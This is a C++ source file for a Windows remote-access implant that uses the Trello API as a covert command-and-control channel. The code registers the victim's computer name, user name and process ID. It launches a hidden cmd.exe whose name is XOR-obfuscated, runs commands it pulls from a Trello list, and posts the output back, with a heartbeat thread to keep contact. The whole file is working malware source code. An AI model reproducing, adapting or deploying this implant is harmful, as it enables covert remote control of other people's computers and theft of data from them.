// target.cpp — implant: register, poll commands, heartbeat
// Compile: see build.txt

#include "config.h"
#include "http_utils.h"
#include "trello_api.h"

#include <cstdio>
#include <thread>
#include <chrono>
#include <iostream>
#include <vector>
#include <string>
#include <windows.h>
#include <atomic>

std::atomic<int> g_commandPollIntervalSecs{10};

HANDLE g_hShellStdinWrite  = NULL;
HANDLE g_hShellStdoutRead  = NULL;
HANDLE g_hShellProcess     = NULL;
bool   g_sessionActive     = false;

const std::string END_MARKER = "___CMD_END___";

// Add this function before StartSession()
std::string GetShellCommandLine() {
    // XOR-encoded bytes for "cmd.exe /D /Q" with key 0x5A
    unsigned char encoded[] = {
        0x39, 0x37, 0x3E, 0x74, 0x3F, 0x22, 0x3F,
        0x7A, 0x75, 0x1E, 0x7A, 0x75, 0x0B
    };
    const unsigned char key = 0x5A;

    std::string cmd;
    cmd.reserve(sizeof(encoded));

    for (unsigned char c : encoded) {
        cmd.push_back(static_cast<char>(c ^ key));
    }

    return cmd;
}

// ------------------------------------------------------------
// Persistent cmd.exe session
// ------------------------------------------------------------
bool StartSession() {
    if (g_sessionActive) return true;

    HANDLE hChildStdinRead, hChildStdinWrite;
    HANDLE hChildStdoutRead, hChildStdoutWrite;
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };

    if (!CreatePipe(&hChildStdoutRead, &hChildStdoutWrite, &sa, 0)) return false;
    if (!CreatePipe(&hChildStdinRead, &hChildStdinWrite, &sa, 0)) {
        CloseHandle(hChildStdoutRead);
        CloseHandle(hChildStdoutWrite);
        return false;
    }

    SetHandleInformation(hChildStdinWrite, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(hChildStdoutRead, HANDLE_FLAG_INHERIT, 0);

    PROCESS_INFORMATION pi = {0};
    STARTUPINFO si = { sizeof(si) };
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    si.hStdInput  = hChildStdinRead;
    si.hStdOutput = hChildStdoutWrite;
    si.hStdError  = hChildStdoutWrite;

    std::string cmdLine = GetShellCommandLine();
    std::vector<char> cmdBuf(cmdLine.begin(), cmdLine.end());
    cmdBuf.push_back('\0');

    if (!CreateProcess(NULL, cmdBuf.data(), NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi)) {
        CloseHandle(hChildStdinRead);
        CloseHandle(hChildStdinWrite);
        CloseHandle(hChildStdoutRead);
        CloseHandle(hChildStdoutWrite);
        return false;
    }

    CloseHandle(hChildStdinRead);
    CloseHandle(hChildStdoutWrite);

    g_hShellStdinWrite = hChildStdinWrite;
    g_hShellStdoutRead = hChildStdoutRead;
    g_hShellProcess    = pi.hProcess;
    CloseHandle(pi.hThread);
    g_sessionActive = true;
    return true;
}

void StopSession() {
    if (!g_sessionActive) return;

    std::string exitCmd = "exit\r\n";
    DWORD written;
    WriteFile(g_hShellStdinWrite, exitCmd.c_str(), (DWORD)exitCmd.size(), &written, NULL);

    WaitForSingleObject(g_hShellProcess, 2000);
    TerminateProcess(g_hShellProcess, 0);

    CloseHandle(g_hShellStdinWrite);
    CloseHandle(g_hShellStdoutRead);
    CloseHandle(g_hShellProcess);

    g_hShellStdinWrite = NULL;
    g_hShellStdoutRead = NULL;
    g_hShellProcess    = NULL;
    g_sessionActive    = false;
}

std::string FeedCommand(const std::string& cmd) {
    if (!g_sessionActive) return "No active session";

    std::string fullCmd = cmd + " & echo " + END_MARKER + "\r\n";
    std::cout << "[*] Sending command: " << fullCmd << std::endl;

    DWORD written;
    if (!WriteFile(g_hShellStdinWrite, fullCmd.c_str(), (DWORD)fullCmd.size(), &written, NULL)) {
        std::cerr << "[-] Error: Failed to write to shell stdin.\n";
        return "Write to shell failed";
    }

    std::string output;
    char buf[4096];
    DWORD read;
    DWORD bytesAvail = 0;

    while (ReadFile(g_hShellStdoutRead, buf, sizeof(buf), &read, NULL) && read > 0) {
        output.append(buf, read);
        std::cout << "[*] Read " << read << " bytes from shell stdout.\n";

        if (output.find(END_MARKER) != std::string::npos) {
            std::this_thread::sleep_for(std::chrono::milliseconds(50));
            while (PeekNamedPipe(g_hShellStdoutRead, NULL, 0, NULL, &bytesAvail, NULL) && bytesAvail > 0) {
                if (ReadFile(g_hShellStdoutRead, buf, sizeof(buf), &read, NULL) && read > 0) {
                    output.append(buf, read);
                }
            }
            break;
        }
    }

    size_t markerPos = output.find(END_MARKER);
    if (markerPos != std::string::npos) {
        output.erase(markerPos);
        while (!output.empty() && (output.back() == '\n' || output.back() == '\r')) {
            output.pop_back();
        }
    }

    std::cout << "[*] Final output after cleanup:\n" << output << std::endl;
    return output;
}

// ------------------------------------------------------------
// Host identity + registration
// ------------------------------------------------------------
std::string GetSystemName() {
    char buf[MAX_COMPUTERNAME_LENGTH + 1];
    DWORD size = sizeof(buf);
    GetComputerNameA(buf, &size);
    return std::string(buf);
}

std::string GetLocalUserName() {
    char buf[256];
    DWORD size = sizeof(buf);
    GetUserNameA(buf, &size);
    return std::string(buf);
}

std::string GetPID() {
    return std::to_string(GetCurrentProcessId());
}

std::string PostSystemConfig(const std::string& sysName,
                             const std::string& userName,
                             const std::string& pid) {
    std::string cardName = sysName + "|" + userName + "|" + pid;
    std::string jsonBody =
        "{\"idList\":\"" + JsonEscape(RESULTS_LIST_ID) +
        "\",\"name\":\"" + JsonEscape(cardName) +
        "\",\"desc\":\"\"}";

    std::string urlPath = "/1/cards?key=" + API_KEY + "&token=" + TOKEN;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string response = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);

    size_t pos = response.find("\"id\":\"");
    if (pos != std::string::npos) {
        pos += 6;
        size_t end = response.find("\"", pos);
        if (end != std::string::npos)
            return response.substr(pos, end - pos);
    }
    return "";
}

// ------------------------------------------------------------
// Worker threads
// ------------------------------------------------------------
void CommandPollingLoop(const std::string& cmdListId, const std::string& resListId) {
    std::cout << "[Thread] Command polling started.\n";
    while (true) {
        std::cout << "[*] Polling for commands on private list...\n";
        std::string listPath = "/1/lists/" + cmdListId + "/cards?filter=open";
        std::wstring wListPath = BuildPath(listPath);
        std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());

        std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");
        std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");

        if (!cardIds.empty()) {
            std::string cmdId   = cardIds[0];
            std::string command = cardNames[0];
            std::cout << "[*] Command ID: " << cmdId << ", Name: " << command << std::endl;

            if (command.rfind("!set_poll ", 0) == 0) {
                try {
                    int secs = std::stoi(command.substr(10));
                    if (secs < 1) secs = 1;
                    g_commandPollIntervalSecs = secs;
                    PostResults(command, "Command poll interval set to " + std::to_string(secs) + " seconds.", resListId);
                } catch (...) {
                    PostResults(command, "Invalid interval. Use: !set_poll <seconds>", resListId);
                }
                DeleteCommandCard(cmdId);
            }
            else if (command == "!session_start") {
                if (!g_sessionActive) {
                    if (StartSession())
                        PostResults("!session_start", "Session started.", resListId);
                    else
                        PostResults("!session_start", "Failed to start session.", resListId);
                } else {
                    PostResults("!session_start", "Session already active.", resListId);
                }
                DeleteCommandCard(cmdId);
            }
            else if (command == "!session_stop") {
                if (g_sessionActive) {
                    StopSession();
                    PostResults("!session_stop", "Session stopped.", resListId);
                } else {
                    PostResults("!session_stop", "No active session.", resListId);
                }
                DeleteCommandCard(cmdId);
            }
            else if (g_sessionActive) {
                std::string result = FeedCommand(command);
                DWORD exitCode;
                if (!GetExitCodeProcess(g_hShellProcess, &exitCode) || exitCode != STILL_ACTIVE) {
                    StopSession();
                    result += "\n[Shell terminated unexpectedly]";
                }
                PostResults(command, result, resListId);
                DeleteCommandCard(cmdId);
            }
        }

        std::this_thread::sleep_for(std::chrono::seconds(g_commandPollIntervalSecs.load()));
    }
}

void HeartbeatLoop(const std::string& statusCardId) {
    std::cout << "[Thread] Heartbeat started.\n";
    while (true) {
        std::string putPath = "/1/cards/" + statusCardId + "?key=" + API_KEY + "&token=" + TOKEN;
        std::wstring wPutPath(putPath.begin(), putPath.end());
        std::string putBody = "{\"desc\":\"" + std::to_string(std::time(nullptr)) + "\"}";
        HttpPut(L"api.trello.com", wPutPath.c_str(), putBody);
        std::cout << "[Heartbeat] Updated status card.\n";
        std::this_thread::sleep_for(std::chrono::seconds(30));
    }
}

// ------------------------------------------------------------
// Entry point
// ------------------------------------------------------------
int main() {
    std::string sysName  = GetSystemName();
    std::string userName = GetLocalUserName();
    std::string pid      = GetPID();

    std::string myCardId = PostSystemConfig(sysName, userName, pid);
    if (myCardId.empty()) {
        Sleep(5000);
        return 1;
    }
    std::cout << "[+] Registration card posted: " << myCardId << std::endl;

    std::string cmdListId, resListId;
    bool gotLists = false;

    while (!gotLists) {
        std::string cardPath = "/1/cards/" + myCardId + "?key=" + API_KEY + "&token=" + TOKEN;
        std::wstring wCardPath(cardPath.begin(), cardPath.end());
        std::string cardJson = HttpGet(L"api.trello.com", wCardPath.c_str());

        if (!cardJson.empty()) {
            std::string desc = JsonExtractString(cardJson, "desc");
            std::cout << "Description: " << desc << std::endl;
            size_t p1 = desc.find("\"cmdListId\":\"");
            size_t p2 = desc.find("\"resListId\":\"");
            if (p1 != std::string::npos && p2 != std::string::npos) {
                p1 += 13;
                size_t e1 = desc.find("\"", p1);
                cmdListId = desc.substr(p1, e1 - p1);

                p2 += 13;
                size_t e2 = desc.find("\"", p2);
                resListId = desc.substr(p2, e2 - p2);

                gotLists = true;
                std::cout << "[+] Received private lists: CMD=" << cmdListId
                          << " RES=" << resListId << std::endl;
            }
        }

        if (!gotLists) {
            std::cout << "[*] Waiting for attacker to provision lists...\n";
            Sleep(5000);
        }
    }

    std::string targetKey = sysName + "|" + userName + "|" + pid;

    std::string statusCardId;
    std::string resp = PostResults(targetKey, "Target has started polling on the Command list", STATUS_LIST_ID);
    if (resp.empty()) {
        std::cerr << "[-] Error: Failed to post status message.\n";
        return 1;
    }
    std::cout << "[+] Status message posted: " << resp << std::endl;

    size_t pos = resp.find("\"id\":\"");
    if (pos != std::string::npos) {
        pos += 6;
        size_t end = resp.find("\"", pos);
        if (end != std::string::npos) {
            statusCardId = resp.substr(pos, end - pos);
        }
    }

    std::thread cmdThread(CommandPollingLoop, cmdListId, resListId);
    std::thread heartbeatThread(HeartbeatLoop, statusCardId);
    cmdThread.detach();
    heartbeatThread.detach();

    std::cout << "[+] Both threads running. Main thread will now wait indefinitely...\n";
    while (true) {
        std::this_thread::sleep_for(std::chrono::hours(24));
    }
    return 0;
}
